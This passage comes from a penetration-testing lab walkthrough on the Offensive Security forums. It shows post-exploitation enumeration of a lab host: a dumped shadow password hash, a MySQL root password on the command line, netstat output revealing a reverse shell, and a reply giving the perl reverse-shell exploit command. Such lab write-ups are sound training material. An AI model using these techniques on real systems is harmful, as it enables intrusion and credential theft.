                  landscape:*:16352:0:99999:7:::
                  sshd:*:16352:0:99999:7:::
                  gibson:$6$zaB89NHR$igJDYzOI.ZmHeTj1xqkXmGoUkjLJrMojh2T1ytnFrYzajTAh7gxP0aAZ/5EsdnVS35uOa278ixXRn2Bbl9kR70:16352:0:99999:7:::
                  ossec:!:16352:0:99999:7:::
                  ossecm:!:16352:0:99999:7:::
                  ossecr:!:16352:0:99999:7:::
                  root@alpha:~#




26 of 30                                                                                                                            5/10/17, 9:57 AM

## Page 91

Offensive Security's Complete Guide to Alpha - Page 3                              https://forums.offensive-security.com/showthread.php?t=4689&page=3




              Network Connections
              Let's check to see if this machine is communicating to any other machine in the network currently:
              Note, we already did this before when doing our information gathering for the privilege escalation.

                 Code:
                  root@alpha:~# netstat -antup
                  netstat -antup
                  Active Internet connections (servers and established)
                  Proto Recv-Q Send-Q Local Address           Foreign Address               State       PID/Program name
                  tcp        0      0 127.0.0.1:3306          0.0.0.0:*                     LISTEN      918/mysqld
                  tcp        0      0 0.0.0.0:22              0.0.0.0:*                     LISTEN      854/sshd
                  tcp        0    169 10.11.1.71:45021        10.11.0.4:443                 ESTABLISHED 1685/bash
                  tcp6       0      0 :::80                   :::*                          LISTEN      1169/apache2
                  tcp6       0      0 :::22                   :::*                          LISTEN      854/sshd
                  tcp6       0      0 10.11.1.71:80           10.11.0.4:34150               ESTABLISHED 1210/apache2
                  udp        0      0 0.0.0.0:1514            0.0.0.0:*                                 1349/ossec-remoted
                  root@alpha:~#




              Can also check logs for various services.
              Nothing really stands out here, can't see any other machines in 10.11.1.0/24.



              Database
              Is there anything stored in the MySQL database *cough* You have been checking every database you came across right
              *cough*?
              Note, we already did this before when doing our information gathering for the privilege escalation.

                 Code:
                  root@alpha:~# mysql -uroot -pzaq1xsw2cde3 -e 'show databases;'
                  mysql -uroot -pzaq1xsw2cde3 -e 'show databases;'
                  +--------------------+
                  | Database           |
                  +--------------------+
                  | information_schema |




27 of 30                                                                                                                            5/10/17, 9:57 AM

## Page 92

Offensive Security's Complete Guide to Alpha - Page 3                                https://forums.offensive-security.com/showthread.php?t=4689&page=3


                  | mysql              |
                  | performance_schema |
                  | phpmyadmin         |
                  | wingnut            |
                  +--------------------+
                  root@alpha:~#




              User Folders

              We already checked to see what's in the root's home folder, but what about any other users on the box?

                 Code:
                  root@alpha:~# ls -lahR /home/
                  ls -lahR /home/
                  /home/:
                  total 12K
                  drwxr-xr-x 3 root    root   4.0K Oct 9        2014 .
                  drwxr-xr-x 22 root   root   4.0K Oct 11       2014 ..
                  drwxr-xr-x 3 gibson gibson 4.0K Oct 28        2014 gibson

                  /home/gibson:
                  total 28K
                  drwxr-xr-x 3 gibson gibson 4.0K Oct 28 2014 .
                  drwxr-xr-x 3 root   root   4.0K Oct 9 2014 ..
                  -rw------- 1 gibson gibson   28 May 9 08:05 .bash_history
                  -rw-r--r-- 1 gibson gibson 220 Oct 9 2014 .bash_logout
                  -rw-r--r-- 1 gibson gibson 3.6K Oct 9 2014 .bashrc
                  drwx------ 2 gibson gibson 4.0K Oct 9 2014 .cache
                  -rw-r--r-- 1 gibson gibson 675 Oct 9 2014 .profile

                  /home/gibson/.cache:
                  total 8.0K
                  drwx------ 2 gibson gibson 4.0K Oct 9        2014 .
                  drwxr-xr-x 3 gibson gibson 4.0K Oct 28       2014 ..
                  -rw-r--r-- 1 gibson gibson    0 Oct 9        2014 motd.legal-displayed
                  root@alpha:~#




              Note, this is "trusting" that all the user's home folders are set to /home, which isn't always the case (so it's worth checking
              /etc/passwd!)




28 of 30                                                                                                                                        5/10/17, 9:57 AM

## Page 93

Offensive Security's Complete Guide to Alpha - Page 3                                  https://forums.offensive-security.com/showthread.php?t=4689&page=3




              Nothing really stands out. No ".*_history" files, ".ssh" or ".gpg".



              GUI

              The target does not have any GUI running (so no X11 server running), so there isn't anything going to be saved in a web
              browser with any loot for us (e.g. history, saved passwords, homepage etc), or "recently opened" applications/files:

                 Code:
                     root@alpha:~# pidof X
                     pidof X
                     root@alpha:~#




              Last edited by g0tmi1k; 08-15-2016 at 12:01 PM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                             Reply     Reply With Quote



                07-22-2016,    07:05 AM                                                                                                    #28

              ucki                                                                                                      Join Date:    Apr 2016
              Member
                                                                                                                        Posts:             82




              Nice writeup. So my ass kicking finally got to a point. Greetings Ucki



              My blog: https://0daylego.wordpress.com/
              My git (Including Recon Pack, Latex templates etc etc): https://github.com/ucki/



                                                                                                             Reply     Reply With Quote




29 of 30                                                                                                                                   5/10/17, 9:57 AM

## Page 94

Offensive Security's Complete Guide to Alpha - Page 3                                               https://forums.offensive-security.com/showthread.php?t=4689&page=3



                 07-22-2016,       08:41 PM                                                                                                                           #29

              OS-22427                                                                                                                         Join Date:     May 2016
              Junior Member
                                                                                                                                               Posts:                   1




              Thanks, excellent write up, appreciate the walk-through



                                                                                                                                 Reply        Reply With Quote



                 07-23-2016,       04:59 PM                                                                                                                           #30

              OS-19845                                                                                                                         Join Date:      Jan 2016
              Junior Member
                                                                                                                                               Posts:                   4




              Very well written and informative. one thing that I messed up the first time:
              USE
              python alpha-root.py -c '/usr/bin/perl /tmp/alpha-shell.py'

              NOT
              python alpha-root.py -c '/usr/bin/perl alpha-shell.py'

              The full path to the perl reverse shell is key



                                                                                                                                 Reply        Reply With Quote



                Reply to Thread                                                                                   Page 3 of 10    First     1 2 3 4 5 ...            Last

                                                                                                                                   Quick Navigation     10.11.1.71     Top


                                                                              « Previous Thread | Next Thread »




              Posting Permissions

              You may post new threads                         BB code is On
              You may post replies                             Smilies are On
              You may post attachments                         [IMG] code is On
              You may edit your posts                          [VIDEO] code is On
                                                               HTML code is Off

                                                               Forum Rules




              -- Perfexion-Red                                                                                    | Contact Us | Offensive Security Training | Archive |


            All times are GMT. The time now is 04:57 PM.
            Powered by vBulletin® Version 4.2.4
            Copyright © 2017 vBulletin Solutions, Inc. All rights reserved.
            Offensive Security
            Skin designed by: SevenSkins




30 of 30                                                                                                                                                              5/10/17, 9:57 AM
